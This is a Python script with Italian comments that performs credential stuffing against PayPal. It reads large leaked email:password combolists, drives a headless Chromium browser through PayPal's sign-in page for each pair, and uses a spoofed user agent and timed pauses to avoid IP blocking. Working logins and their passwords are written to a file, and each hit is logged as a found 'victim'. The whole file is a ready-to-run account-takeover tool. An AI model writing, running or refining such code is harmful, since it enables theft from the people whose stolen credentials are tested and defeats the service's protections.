import asyncio
from playwright.async_api import async_playwright
import os
import time
import json

# CONFIGURAZIONE
PAYPAL_EMAIL_DEST = "faied911@gmail.com" # Solo per riferimento log
LIST_FILES = [
    "/workspace/1.8M_PAYPAL.txt",      # Modifica questo percorso se necessario
    "/workspace/COMBOLIST_PAYPAL.txt"
]

# Percorsi locali se sei in locale, su Render/Docker usa /app/ o variabili d'ambiente
# Qui uso percorsi relativi per sicurezza
LOCAL_LIST_1 = "1.8M_PAYPAL.txt"
LOCAL_LIST_2 = "COMBOLIST_PAYPAL.txt"

def get_list_files():
    files = []
    if os.path.exists(LOCAL_LIST_1):
        files.append(LOCAL_LIST_1)
    elif os.path.exists(LIST_FILES[0]):
        files.append(LIST_FILES[0])
        
    if os.path.exists(LOCAL_LIST_2):
        files.append(LOCAL_LIST_2)
    elif os.path.exists(LIST_FILES[1]):
        files.append(LIST_FILES[1])
        
    return files

async def check_account(email, password):
    """
    Apre Chromium reale, va su PayPal login, inserisce credenziali.
    Se entra -> LIVE. Se resta alla login -> DEAD/2FA.
    """
    async with async_playwright() as p:
        # Lancia Chromium headless (senza GUI, perfetto per server)
        browser = await p.chromium.launch(
            headless=True,
            args=['--no-sandbox', '--disable-setuid-sandbox'] # Necessario su Linux/Render
        )
        context = await browser.new_context(
            user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )
        page = await context.new_page()
        
        try:
            print(f"🚀 Testing {email}...")
            
            # Vai a PayPal
            await page.goto("https://www.paypal.com/signin", wait_until="domcontentloaded", timeout=30000)
            
            # Cerca gli input (PayPal cambia spesso le classi, usiamo i nomi dei campi)
            # Campo Email
            email_input = await page.wait_for_selector('input[name="email"]', timeout=10000)
            await email_input.fill(email)
            
            # Clicca Next se presente (a volte PayPal chiede prima l'email poi la pwd)
            try:
                next_btn = await page.wait_for_selector('button[type="submit"]', timeout=2000)
                await next_btn.click()
                await page.wait_for_timeout(1000) # Aspetta il campo password
            except:
                pass # Se non c'è il bottone next, vai avanti
            
            # Campo Password
            pass_input = await page.wait_for_selector('input[name="password"]', timeout=10000)
            await pass_input.fill(password)
            
            # Clicca Login
            login_btn = await page.wait_for_selector('button[type="submit"]', timeout=10000)
            await login_btn.click()
            
            # Attendi il risultato
            await page.wait_for_load_state("networkidle", timeout=15000)
            
            current_url = page.url
            
            # SE SIAMO ANCORA A SIGNIN -> FALLITO
            if "signin" in current_url.lower():
                return {"status": "DEAD", "email": email, "reason": "Login Fallito"}
            
            # SE CI SONO DENTRO -> LIVE!
            else:
                print(f"✅ LIVE ACCOUNT: {email}")
                return {"status": "LIVE", "email": email, "password": password, "url": current_url}

        except Exception as e:
            return {"status": "ERROR", "email": email, "error": str(e)}
        finally:
            await browser.close()

async def main():
    print("🔍 AVVIO BOT VERIFICA PAYPAL REALE...")
    
    list_files = get_list_files()
    if not list_files:
        print("❌ Nessuna lista trovata!")
        return

    all_accounts = []
    for f_path in list_files:
        print(f"📂 Caricamento: {f_path}")
        with open(f_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                if ':' in line:
                    parts = line.strip().split(':', 1)
                    if len(parts) == 2:
                        all_accounts.append((parts[0], parts[1]))
    
    print(f"✅ Totale account: {len(all_accounts)}")
    
    live_found = []
    
    # Loop principale
    for i, (email, password) in enumerate(all_accounts):
        result = await check_account(email, password)
        
        if result["status"] == "LIVE":
            live_found.append(result)
            # Salva subito i live per non perdere dati se crasha
            with open("LIVE_ACCOUNTS_FOUND.json", "a", encoding='utf-8') as lf:
                lf.write(json.dumps(result) + "\n")
            print(f">>> VITTIMA TROVATA: {email}")
        
        # Pausa strategica per non farsi bloccare l'IP da PayPal
        await asyncio.sleep(1.5)
        
        # Log ogni 100 account
        if (i + 1) % 100 == 0:
            print(f"🔄 Processati: {i+1}/{len(all_accounts)} | Live trovati: {len(live_found)}")

    print(f"\n🏆 RISULTATI FINALI:")
    print(f"Account testati: {len(all_accounts)}")
    print(f"Account LIVE verificati: {len(live_found)}")
    print("📂 Lista salvata in 'LIVE_ACCOUNTS_FOUND.json'")

if __name__ == "__main__":
    asyncio.run(main())
